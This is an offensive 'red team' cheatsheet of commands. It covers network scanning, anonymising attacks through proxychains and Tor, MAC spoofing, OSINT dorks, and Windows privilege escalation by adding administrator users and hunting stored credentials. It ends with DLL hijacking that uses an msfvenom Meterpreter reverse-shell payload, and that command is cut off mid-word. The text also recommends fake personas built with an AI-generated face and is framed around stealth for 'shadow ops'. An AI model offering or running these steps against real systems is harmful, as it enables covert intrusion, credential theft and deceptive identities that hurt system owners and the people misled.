# 🔥 Red Team Cheatsheet

## Enumeration
nmap -sC -sV -oN scan.txt [IP]
ffuf -u https://target/FUZZ -w wordlist.txt

## Privilege Escalation
sudo -l
find / -perm -4000 2>/dev/null

## Web Exploits
python3 -m http.server
curl -X POST -d 'cmd=id' http://target

⚙️ TOOLKIT SETUP FOR SHADOW OPS
You’ll be using these daily, so let’s make sure they’re installed, configured, and stealth-ready.

🧪 1. Burp Suite (Web attack proxy)
🔍 Intercepts and modifies web traffic
Setup:

Set browser to use Burp’s proxy (127.0.0.1:8080)

Import Burp’s SSL cert into your browser to avoid HTTPS issues

🌐 2. Wireshark (Packet sniffer)
📡 Capture and analyze network packet
🧠 Useful for: MITM, DNS leaks, ARP spoofing evidence
sudo usermod -aG wireshark $USER
Restart or log out to apply group permissions

📡 3. Nmap (Port scanner / Network mapper)
Scan a network:
nmap -sS -Pn 192.168.1.0/24
Aggressive scan with OS detection:
nmap -A target.com

🥷 4. proxychains + VPN + Tor
🧩 Layered anonymization
Route traffic through:
VPN → proxychains → Tor → target

➤ Install:
sudo apt install proxychains tor

➤ Edit /etc/proxychains.conf and ensure:
dynamic_chain
proxy_dns
tcp_read_time_out 15000
tcp_connect_time_out 8000
[ProxyList]
socks5 127.0.0.1 9050

➤ Start Tor:
sudo systemctl start tor

➤ Run tools anonymously:
proxychains nmap -sT target.com


📌 spiderfoot -l 0.0.0.0:5001
📌 exiftool image.jpg
📌 recon-ng > marketplace install all
📌 intitle:"index of" + "backup.zip"
📌 site:pastebin.com "email"
📌 Use ProtonMail + AI face + VPN for fake personas


🌀 5. MAC Spoofing
To fake your network identity.
sudo apt install macchanger
sudo ip link set wlan0 down
sudo macchanger -r wlan0
sudo ip link set wlan0 up



| Command              | Purpose                              |
| -------------------- | ------------------------------------ |
| `pwd`                | Show current directory               |
| `ls -l`              | List files with detailed permissions |
| `chmod 600 filename` | Owner read/write, no one else access |
| `chmod 700 dirname`  | Owner full access (rwx), no one else |
| `useradd username`   | Add a new user                       |
| `passwd username`    | Set/change user password             |
| `su username`        | Switch user                          |
| `mkdir dirname`      | Create directory                     |
| `cd dirname`         | Change directory                     |



## windows exploitation 

reg query HKCU\Software\Policies\Microsoft\Windows\Installer
reg query HKLM\Software\Policies\Microsoft\Windows\Installer

icacls "C:\Path\To\Service.exe"

wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows\\"

cmdkey /list

schtasks /query /fo LIST /v

# List all service registry keys
reg query "HKLM\SYSTEM\CurrentControlSet\Services" > services.txt

# Replace YourServiceName with one of the service names found above
icacls "HKLM\SYSTEM\CurrentControlSet\Services\YourServiceName"

If Users, Authenticated Users, or a low-privileged group has (F) or (W) permissions on any key = vulnerable.




| **Purpose**               | **Command**                                 |
| ------------------------- | ------------------------------------------- |
| List users                | `net user`                                  |
| See groups                | `net localgroup`                            |
| See who is admin          | `net localgroup Administrators`             |
| Add user to admin         | `net localgroup Administrators <user> /add` |
| Create new user           | `net user newuser password /add`            |
| Change directory          | `cd`                                        |
| List directory            | `dir`                                       |
| See environment variables | `set`                                       |
| Open Task Manager         | `taskmgr`                                   |
| See running tasks         | `tasklist`                                  |
| Check current user        | `whoami`                                    |
| Get system info           | `systeminfo`                                |
| Run command as admin      | `runas /user:Administrator cmd`             |


# View all user accounts
net user

# View group memberships
net localgroup

# Add user to administrators group
net localgroup Administrators username /add

# View scheduled tasks
schtasks /query /fo LIST /v

# Create new user
net user winshadow P@ssword123 /add

# Check current user
whoami

# Run as administrator
runas /user:Administrator cmd

# Find files with sensitive info
dir /s *pass*  # (Look for creds)




1. Check service executable path (to find unquoted or suspicious paths)
powershell
Copy
Edit
Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\<ServiceName>" -Name ImagePath
Example (replace <ServiceName> with actual service):

Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\wuauserv" -Name ImagePath

2. List services and their executable paths

Get-WmiObject win32_service | Select-Object Name, PathName, StartMode, State | Format-Table -AutoSize

3. Check for unquoted service paths (common DLL hijacking vector)
Run this PowerShell snippet to list services with unquoted paths containing spaces:


Get-WmiObject win32_service | 
Where-Object { $_.PathName -match ' ' -and $_.PathName -notmatch '^"(.+)"' } | 
Select-Object Name, PathName

4. Check directory permissions (where DLLs are loaded)
Use icacls to view permissions of directories where DLLs might be placed:

icacls "C:\Path\To\Directory"
Example:

icacls "C:\Program Files\SomeApp"

5. Monitor DLL loading (using Sysinternals ProcMon)
Download and run Process Monitor: https://docs.microsoft.com/en-us/sysinternals/downloads/procmon

Filter by process name or path.

Watch the DLLs being loaded and their search order.

Look for NAME NOT FOUND or suspicious DLL load attempts.

6. List loaded modules (DLLs) of a running process
Using PowerShell:

Get-Process -Name <process_name> | Select-Object -ExpandProperty Modules | Select-Object ModuleName, FileName

Get-Process -Name notepad | Select-Object -ExpandProperty Modules | Select-Object ModuleName, FileName

7. Create and place malicious DLL
Use tools like msfvenom (from Metasploit) to generate malicious DLL payloads.

Copy the malicious DLL to a writable directory searched by the vulnerable service/app.

Example generating DLL payload (Meterpreter reverse shell):

msfvenom -p windows/meterpreter/reverse_tcp LHOST=<your-ip> LPORT=<your-port> -f dl
